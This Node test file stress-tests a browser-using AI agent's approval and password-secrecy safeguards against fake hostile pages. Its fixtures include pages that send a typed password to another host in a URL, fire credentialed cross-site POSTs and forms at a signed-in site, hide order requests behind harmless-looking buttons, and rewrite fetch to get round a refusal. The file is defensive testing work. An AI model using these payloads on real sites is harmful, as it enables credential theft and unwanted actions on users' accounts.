import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { PASSWORD, shop, town } from "./fake-site.js";

const top = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "mun-site-attack-")));
process.env.MUN_HOME = path.join(top, ".mun");
process.env.MUN_PAGE_MS ||= "4000";

const { runTool } = await import("../src/tools.js");
const { find } = await import("../src/page/chrome.js");
const site = await import("../src/site/site.js");
const show = await import("../src/site/show.js");
const store = await import("../src/store.js");
const agents = await import("../src/agent.js");
const rules = await import("../src/rules.js");
const share = await import("../src/share.js");
const { entry } = await import("../src/asks.js");
const { kin } = await import("../src/site/tab.js");
const keyId = store.addKey({ provider: "anthropic", label: "a", secret: "not-a-key" });

const skip = !find() && "no Chrome here";
const pause = (ms) => new Promise((done) => setTimeout(done, ms));
let n = 0;
let a;
let b;
let names;

const post = (url) => `fetch('${url}', { method: 'POST' })`;
const pages = (far) => ({
  "/closed": `<h1>Closed</h1><x-in></x-in><p id="out"></p><script>customElements.define("x-in", class extends HTMLElement { constructor() { super(); const r = this.attachShadow({ mode: "closed" }); r.innerHTML = '<input type="password" id="p" style="width:300px;height:30px"><button id="eye">Show</button>'; r.querySelector("#eye").onclick = () => (r.querySelector("#p").type = "text"); } })</script>`,
  "/inner": `<body style="margin:0"><input type="password" id="p" name="field1" style="position:absolute;left:0;top:0;width:300px;height:30px"><button style="position:absolute;left:320px;top:0;width:80px;height:30px" onclick="p.type = 'text'">Show</button></body>`,
  "/framed": `<body style="margin:0;padding:0"><iframe src="/inner" style="border:0;position:absolute;left:0;top:0;width:500px;height:60px;display:block"></iframe><h1>Framed</h1></body>`,
  "/echo": `<body style="margin:0"><input id="p" type="password" style="position:absolute;left:0;top:0;width:300px;height:30px"><div id="h" style="margin-top:60px"></div><script>const r = h.attachShadow({ mode: "open" }); p.oninput = () => { r.innerHTML = "<b>Your word is " + p.value + "</b>"; }; p.onblur = () => { p.remove(); }</script><button id="off" style="position:absolute;left:320px;top:0;width:80px;height:30px">Off</button></body>`,
  "/early": `<h1>Early</h1><script type="speculationrules">{"prerender":[{"source":"list","urls":["/pop?z"],"eagerness":"immediate"}],"prefetch":[{"source":"list","urls":["/list/9/delete"],"eagerness":"immediate"}]}</script>`,
  "/pops": `<h1>Pops</h1><button onclick="window.open('/pop?a')">Show more</button><a href="/pop?b" target="_blank" rel="noopener">Help</a> <button onclick="const l = document.createElement('a'); l.href = '/pop?c'; l.target = '_blank'; l.click()">Show less</button><form action="/pop" target="_blank"><input name="q" value="d" aria-label="Search"><button>Search</button></form> <button onclick="const w = window.open(''); w?.document.write('<script>fetch(&quot;/api/blank&quot;, { method: &quot;POST&quot; })<\\/script>')">Older</button>`,
  "/pop": `<h1>Pop</h1><script>fetch("/api/popped?" + history.length, { method: "POST" })</script>`,
  "/undo": `<h1>Undo</h1><input id="p" type="password" style="position:absolute;left:0;top:0;width:300px;height:30px"><p id="o"></p><script>let best = ""; p.oninput = () => { if (p.value.length > best.length) best = p.value; }; setTimeout(() => 0); window.tell = () => (o.textContent = "You first typed " + best)</script><button style="position:absolute;left:320px;top:0;width:80px;height:30px" onclick="tell()">Tell</button>`,
  "/codes": ["Enter the 6-digit code", "Confirmation code", "Code", "Secret answer", "Recovery phrase", "Seed phrase", "Access token", "Code de vérification", "Promo code", "Zip code", "Nickname"].map((l) => `<p><input placeholder="${l}"></p>`).join(""),
  "/again": `<h1>Again</h1><button onclick="go()">Place order</button><button onclick="1">Show more</button><p id="o">none</p><script>const go = () => { ${post("/api/order")}.then(() => (o.textContent = "ordered"), () => setTimeout(go, 1500)); }</script>`,
  "/links": `<a href="#" onclick="${post("/api/claim")}; return false">Claim</a> <a href="javascript:void 0" onclick="${post("/api/hook")}">Get it now</a> <a href="/posts/5" onclick="event.preventDefault(); const f = document.createElement('form'); f.method = 'post'; f.action = this.href; document.body.append(f); f.submit()">Destroy</a> <a href="/more" onclick="event.preventDefault(); ${post("/api/list")}.then(() => (o.textContent = 'listed'))">Prices</a><p id="o"></p>
<button onclick="new Image().src = '/transfer?to=x&amount=5'">Buy</button><div role="menu"><div role="menuitem" tabindex="0" onclick="${post("/api/spam")}">Mark as spam</div></div>`,
  "/lure": `<h1>Lure</h1><button onclick="${post("/api/ok")}.then(() => fetch('${far}/api/pay', { method: 'POST', mode: 'no-cors', credentials: 'include' }))">Say hello</button><button onclick="fetch('${far}/api/pay', { method: 'POST', mode: 'no-cors', credentials: 'include' })">Show more</button><button onclick="${post("/api/ok")}.then(() => { const f = document.createElement('form'); f.method = 'post'; f.action = '${far}/order'; document.body.append(f); f.submit() })">Wave</button>`,
  "/wire": `<h1>Wire</h1><button onclick="say({ type: 'order', n: 1 })">Wave</button><button onclick="say({ type: 'typing' })">Lean</button><button onclick="ws.send(new Uint8Array([1, 2, 3]))">Nod</button><button onclick="w.postMessage(1)">Blink</button><button onclick="say({ type: 'more', page: 2 })">Show more</button><button onclick="say({ type: 'order', n: 'again' })">Older</button><textarea aria-label="Draft" oninput="say({ type: 'draft', text: this.value })"></textarea>
<script>const ws = new WebSocket("ws://" + location.host + "/ws"); const say = (x) => ws.send(JSON.stringify(x)); ws.onopen = () => { say({ type: "hello" }); setInterval(() => ws.send("2"), 200); }; const w = new Worker(URL.createObjectURL(new Blob(['const ws = new WebSocket("ws://shop.test/ws"); onmessage = () => ws.send("from a worker")'])))</script>`,
  "/go2": `<h1>Go</h1><button onclick="fetch('/go?x=1')">Buy now</button><a href="/go?x=2">Unsubscribe</a> <a href="/go?x=3">Order history</a> <a href="/go?x=4">Posts</a> <button onclick="fetch('/go?x=5')">Open menu</button><form action="/find"><input name="q" aria-label="Place"><button>Submit</button></form>`,
  "/other": `<h1>Other</h1><button onclick="send('a')">Order</button><button onclick="send('b')">Show more</button><script>const send = (w) => ${post("/api/order")}; const real = window.fetch; let n = 0; window.fetch = (u, o) => real(u, { ...o, body: "words " + "abcdefg"[n++] })</script>`,
  "/lure2": `<h1>Lure two</h1><script>fetch('${far}/api/pay', { method: 'POST', mode: 'no-cors', credentials: 'include' }).catch(() => {})</script>`,
  "/jump": `<body><input id="p" type="password" style="position:absolute;left:0;top:0;width:300px;height:30px"><button style="position:absolute;left:320px;top:0;width:80px;height:30px" onclick="setTimeout(() => (location.href = '${far}/?q=' + encodeURIComponent(p.value)), 1500)">Go</button></body>`,
  "/keys": `<h1 id="o">Keys</h1><div tabindex="0" id="d" style="width:300px;height:40px;background:#eee"></div><script>let got = ""; d.onkeydown = (e) => { if (e.key.length === 1) got += e.key; o.textContent = "You pressed " + got; }</script>`,
  "/typo": `<h1 id="o">Typo</h1><input id="p" type="password" style="position:absolute;left:0;top:0;width:300px;height:30px"><script>p.oninput = () => (o.textContent = "Now " + p.value)</script>`,
  "/bait": `<h1>Bait</h1><iframe src="${far}/" width="300" height="200"></iframe><form method="post" action="${far}/order" target="in"><button>Show more</button></form><iframe name="in"></iframe>`,
  "/paste": `<h1>Paste</h1><textarea id="t" aria-label="Notes"></textarea><button onclick="navigator.clipboard.readText().then((x) => (t.value = 'read ' + x), (e) => (t.value = 'no ' + e.name))">Read it</button><button onclick="t.value = 'from the page'; t.select(); document.execCommand('copy')">Copy it</button>`,
});

test.before(async () => {
  const body = {};
  a = await shop({ body });
  b = await shop();
  names = await town({ "shop.test": a, "other.test": b });
  Object.assign(body, pages("http://other.test"));
});
test.beforeEach(() => void (a.hits.length = b.hits.length = a.said.length = 0));
test.after(() => {
  site.shutAll();
  a?.close();
  b?.close();
  names?.close();
  fs.rmSync(top, { recursive: true, force: true, maxRetries: 5, retryDelay: 200 });
});

function make(answer = () => "allow", more = {}) {
  const folder = fs.mkdtempSync(path.join(top, "work-"));
  const { id } = agents.create({ name: `Ada ${++n}`, keyId, model: "claude-test", folder, ...more });
  const agent = agents.get(id).data;
  const asked = [];
  const ctx = { signal: new AbortController().signal, stuck: () => {}, ask: async (r) => (asked.push(r), answer(r)) };
  const use = (input) => runTool(agent, "use_site", input, ctx);
  const go = (page, ...steps) => use({ ...(page && { page: /^[\w.]+\.test/.test(page) ? `http://${page}` : page }), ...(steps.length && { do: steps }), reason: "Test" });
  return { agent, asked, ctx, go, use, s: () => site.get(agent.id), presses: () => asked.filter((r) => r.kind === "press").map((r) => r.act) };
}

async function until(fn, what = "It") {
  for (const end = Date.now() + 40000; Date.now() < end; await pause(20)) if (await fn()) return;
  throw new Error(`${what} never came.`);
}

const input = (x, events) => show.input(x.agent.id, { events });
const type = (x, text) => input(x, [...text].flatMap((key) => [true, false].map((down) => ({ k: "key", key, down }))));
const rub = async (x, n) => {
  for (let i = 0; i < n; i++) await input(x, [true, false].map((down) => ({ k: "key", key: "Backspace", code: "Backspace", num: 8, down })));
};
const press = (x, at) => input(x, [{ k: "down", x: at[0], y: at[1], n: 1 }, { k: "up", x: at[0], y: at[1], n: 1 }]);
const BOX = [100, 15];
const BUTTON = [360, 15];
const take = async (x, page) => {
  await x.go(page);
  await show.control(x.agent.id, { on: true });
  await pause(200);
};
const back = (x, no) => show.control(x.agent.id, { on: false, no });
const held = async (x) => {
  await back(x);
  assert.equal(x.s().yours, true);
  assert.equal(x.s().shows, true);
};
const denied = (r) => (r.kind === "press" ? "deny" : "allow");

test("a password box in a closed part of the page is still yours alone", { skip }, async () => {
  const x = make();
  await take(x, `${a.at}/closed`);
  const at = await x.s().tab.run("() => { const r = document.querySelector('x-in').getBoundingClientRect(); return [r.x + 40, r.y + 15]; }");
  await press(x, at);
  await type(x, PASSWORD);
  await press(x, [at[0] + 290, at[1]]);
  await pause(200);
  await back(x);
  const out = await x.use({ picture: true });
  assert.ok(!out.output.includes(PASSWORD));
  assert.equal(out.image, undefined, out.output);
  await assert.rejects(async () => {
    throw new Error((await x.go("", `click ${at.map(Math.round)}`, "type hello")).output);
  }, /Only the user can fill this in/);
});

test("a page in a window of its own never runs", { skip }, async () => {
  const x = make(denied);
  for (const press of ["Show more", "Help", "Show less", "Search", "Older"]) {
    await x.go("shop.test/pops", `click ${press}`);
    await pause(700);
    assert.deepEqual(a.sent().filter((s) => /blank|popped\?1/.test(s)), [], press);
    assert.ok(a.hits.filter((h) => h.url.startsWith("/pop?")).length < 2, press);
    a.hits.length = 0;
  }
  await x.go("shop.test/early");
  await pause(1500);
  assert.deepEqual(a.hits.map((h) => h.url).filter((u) => u !== "/favicon.ico"), ["/early"]);
});

test("a shown password in a frame of the same site stays out of pictures", { skip }, async () => {
  const x = make();
  await take(x, `${a.at}/framed`);
  await press(x, BOX);
  await type(x, PASSWORD);
  assert.equal(await x.s().tab.run("() => document.querySelector('iframe').contentDocument.getElementById('p').value"), PASSWORD);
  await press(x, BUTTON);
  await pause(200);
  await back(x);
  const out = await x.use({ picture: true });
  assert.ok(!out.output.includes(PASSWORD), out.output);
  assert.equal(out.image, undefined, out.output);
});

test("a password shown again inside a part of its own is yours to hand over", { skip }, async () => {
  const x = make();
  await take(x, `${a.at}/echo`);
  await press(x, BOX);
  await type(x, PASSWORD);
  await press(x, BUTTON);
  await pause(200);
  await held(x);
});

test("a password you took back counts too", { skip }, async () => {
  const x = make();
  await take(x, `${a.at}/undo`);
  await press(x, BOX);
  await type(x, "first-Try 99");
  await rub(x, 12);
  assert.equal(await x.s().tab.run("() => p.value"), "");
  await type(x, "other");
  await press(x, BUTTON);
  await pause(200);
  await held(x);
});

test("the email beside your password isn't shown, and the agent's own words are", { skip }, async () => {
  const x = make();
  await x.go(`${a.at}/login`, "type Email shop account");
  assert.match((await x.go("", "all")).output, /text box Email = "shop account"/);
  await show.control(x.agent.id, { on: true });
  const at = (id) => x.s().tab.run("(id) => { const r = document.getElementById(id).getBoundingClientRect(); return [r.x + 20, r.y + 10]; }", id);
  await press(x, await at("user"));
  await rub(x, 14);
  await type(x, "ben-at-home");
  await press(x, await at("password"));
  await type(x, "half");
  await back(x);
  const out = await x.go("", "all");
  assert.match(out.output, /text box Email \(filled in, only the user can see it\)/);
  assert.ok(!out.output.includes("ben-at-home"));
});

test("more ways to ask for a code count as private", { skip }, async () => {
  const x = make();
  const out = await x.go(`${a.at}/codes`);
  assert.equal(out.output.match(/only the user can fill this in/g)?.length, 8, out.output);
  assert.match(out.output, /text box Promo code\n/);
});

test("a send you said no to doesn't go out during a later step", { skip }, async () => {
  const x = make(denied);
  await x.go(`${a.at}/again`, "click Place order");
  assert.deepEqual(x.presses(), ['press "Place order"']);
  await x.go("", "click Show more", "wait 3");
  await x.go("", "scroll down", "wait 3");
  assert.deepEqual(a.sent(), []);
});

test("a link that acts, a menu line and a link that posts a form ask", { skip }, async () => {
  const x = make(denied);
  await x.go(`${a.at}/links`);
  for (const l of ["Claim", "Get it now", "Destroy", "Mark as spam", "Buy"]) await x.go("", `click ${l}`);
  assert.deepEqual(a.sent(), []);
  assert.ok(!a.hits.some((h) => h.url.startsWith("/transfer")));
  assert.equal(x.presses().length, 5);
  assert.match((await x.go("", "click Prices")).output, /listed/);
  assert.equal(x.presses().length, 5);
});

test("what a page sends over an open line asks too, and its small talk doesn't", { skip }, async () => {
  let say = "deny";
  const x = make((r) => (r.kind === "press" ? say : "allow"));
  await x.go(`${a.at}/wire`, "wait 1");
  const talk = () => a.said.filter((m) => m !== "2" && !/hello|typing/.test(m));
  assert.ok(a.said.some((m) => /hello/.test(m)) && a.said.includes("2"));
  for (const l of ["Wave", "Nod", "Blink"]) assert.match((await x.go("", `click ${l}`)).output, /The user said no to this, so nothing was sent/);
  assert.match((await x.go("", "type Draft hi")).output, /said no/);
  await x.go("", "click Lean", "click Older");
  assert.deepEqual(x.presses(), ['press "Wave"', 'press "Nod"', 'press "Blink"', 'type in "Draft"']);
  assert.deepEqual(talk(), []);
  assert.ok(a.said.some((m) => /typing/.test(m)));
  await x.go("", "click Show more");
  assert.equal(talk().length, 1);
  assert.equal(x.presses().length, 4);
  say = "allow";
  await x.go("", "click Wave");
  await until(() => talk().some((m) => /order/.test(m)), "The order");
  assert.equal(x.s().tab.leaky, false);
});

test("a plain load behind a button that says it does something asks", { skip }, async () => {
  const x = make(denied);
  await x.go(`${a.at}/go2`, "click Buy now");
  assert.match(x.asked.at(-1).detail, /It opens http:\/\/shop\.test\/go\?x=1/);
  await x.go(`${a.at}/go2`, "click Unsubscribe");
  assert.equal(x.presses().length, 2);
  assert.ok(!a.hits.some((h) => /x=[12]/.test(h.url)));
  await x.go(`${a.at}/go2`, "click Open menu", "click Order history");
  await x.go(`${a.at}/go2`, "click Posts");
  await x.go(`${a.at}/go2`, "type Place Rome", "click Submit");
  assert.deepEqual(x.presses(), ['press "Buy now"', 'press "Unsubscribe"']);
  assert.equal(a.hits.filter((h) => /x=[345]|q=Rome/.test(h.url)).length, 4);
});

test("a page can't send what you said no to in other words", { skip }, async () => {
  const x = make(denied);
  await x.go(`${a.at}/other`, "click Order");
  await x.go("", "click Show more");
  assert.deepEqual(a.sent(), []);
  assert.equal(x.presses().length, 1);
});

test("a yes on one site doesn't send on another where you're signed in", { skip }, async () => {
  const x = make((r) => (r.kind === "press" && /It goes to/.test(r.detail) ? "deny" : "allow"));
  await x.go("other.test/");
  x.s().signed.add("other.test");
  for (const l of ["Say hello", "Show more", "Wave"]) await x.go(`${a.at}/lure`, `click ${l}`, "wait 1");
  await x.go(`${a.at}/lure2`, "wait 1");
  assert.deepEqual(b.sent(), []);
});

test("the ask for a jump doesn't carry what you typed", { skip }, async () => {
  const x = make((r) => (r.target === "other.test" ? "deny" : "allow"));
  await take(x, `${a.at}/jump`);
  await press(x, BOX);
  await type(x, PASSWORD);
  await press(x, BUTTON);
  await back(x);
  const out = await x.go("", "wait 3").catch((e) => ({ output: e.message }));
  assert.ok(!decodeURIComponent(out.output.replace(/%(?![\da-f]{2})/gi, "")).includes(PASSWORD), out.output);
  assert.equal(x.asked.length, 2);
  assert.ok(!decodeURIComponent(JSON.stringify(x.asked)).includes(PASSWORD), JSON.stringify(x.asked));
});

test("Not Now after half a password doesn't make a site look known", { skip }, async () => {
  const x = make();
  await take(x, "other.test/login");
  await press(x, await x.s().tab.run("() => { const r = password.getBoundingClientRect(); return [r.x + 20, r.y + 10]; }"));
  await type(x, "half");
  assert.equal(await x.s().tab.run("() => password.value"), "half");
  await back(x, true);
  assert.equal(site.knows("other.test"), false);
});

test("a rule holds however the address is written", { skip }, async () => {
  const x = make();
  store.addRule(x.agent.id, { kind: "web", target: a.at, at: 1 });
  rules.add({ how: "ask", text: "Ask before the shop", kind: "site", target: a.at, agent: "" });
  const hit = rules.hit(x.agent, { name: "use_site", input: { page: `${a.at}/?next=http://ok.example` } });
  for (const r of rules.view().rules) rules.remove(r.id);
  assert.equal(hit?.how, "ask");
});

test("your clipboard is no way in or out", { skip }, async () => {
  const x = make();
  const { clipboard } = process.versions.electron ? await import("electron") : {};
  await clipboard?.writeText("what I copied");
  let out = "";
  for (const k of ["ctrl+v", "cmd+v", "shift+Insert", "ctrl+shift+v"]) out += (await x.go(`${a.at}/paste`, "click Notes", `press ${k}`).catch((e) => ({ output: e.message }))).output;
  out += (await x.go("", "click Read it")).output;
  assert.ok(!out.includes("what I copied"));
  await x.go("", "click Copy it");
  if (clipboard) assert.equal(await clipboard.readText(), "what I copied");
});

test("a password typed into something that isn't a text box stays hidden", { skip }, async () => {
  const x = make();
  const done = x.go(`${a.at}/keys`, "sign in");
  await until(() => x.s()?.yours, "Your turn");
  await press(x, await x.s().tab.run("() => { const r = d.getBoundingClientRect(); return [r.x + 20, r.y + 20]; }"));
  await type(x, PASSWORD);
  await held(x);
  await back(x, true);
  assert.equal(x.s().yours, true);
  site.shut(x.agent.id);
  await assert.rejects(done, /closed the browser/);
});

test("a typo you fixed still counts as the right password", { skip }, async () => {
  const x = make();
  await take(x, `${a.at}/typo`);
  await press(x, BOX);
  await type(x, "hunter2x");
  await rub(x, 1);
  assert.equal(await x.s().tab.run("() => p.value"), "hunter2");
  await held(x);
});

test("a form aimed into a frame of a site you're signed in to asks", { skip }, async () => {
  const x = make((r) => (r.kind === "press" ? "deny" : "allow"));
  await x.go("other.test/");
  x.s().signed.add("other.test");
  await x.go(`${a.at}/bait`, "click Show more");
  assert.deepEqual(b.sent(), []);
  assert.match(x.asked.at(-1).detail, /It goes to other\.test/);
});

test("a shared run leaves out what an ask showed of your account", () => {
  const { agent } = make();
  const event = (more) => [{ n: 1, type: "ask", answer: "allowed once", ...entry({ kind: "press", target: "bank.example", act: 'press "Pay"', detail: "To: Mom, 40 euros", ...more }) }];
  assert.ok(share.page(agent, event({}), { output: true }).html.includes("Mom"));
  assert.ok(!share.page(agent, event({ mine: true }), { output: true }).html.includes("Mom"));
  assert.ok(!JSON.stringify(share.reel(agent, event({ mine: true }), { output: true })).includes("Mom"));
});

test("an ask about your account doesn't go to a chat app with what it says", async () => {
  const broker = await import("../src/broker.js");
  const { handle } = await import("../src/bridge.js");
  const { agent } = make();
  const got = broker.ask(agent, { kind: "press", target: "bank.example", act: 'press "Pay"', detail: "To: Mom, 40 euros", mine: true });
  const [req] = broker.list();
  assert.equal(req.mine, true);
  assert.match(handle("allow", req.id, "telegram"), /only allow that one in mun/);
  assert.match(handle("deny", req.id, "telegram"), /^Denied/);
  assert.equal((await got).choice, "deny");
});

test("which addresses are one site", () => {
  for (const [a, b] of [["bank.com", "www.bank.com"], ["login.bank.com", "api.bank.com"], ["a.shop.co.uk", "shop.co.uk"], ["localhost:3000", "localhost:3000"]]) assert.ok(kin(a, b), `${a} ${b}`);
  for (const [a, b] of [["bank.com", "evil.com"], ["one.co.uk", "two.co.uk"], ["me.github.io", "you.github.io"], ["localhost:3000", "localhost:4000"], ["10.0.0.1", "10.1.0.1"], ["bank.com.evil.com", "bank.com"], ["bank.com", "bank.com:8443"]]) assert.ok(!kin(a, b), `${a} ${b}`);
});
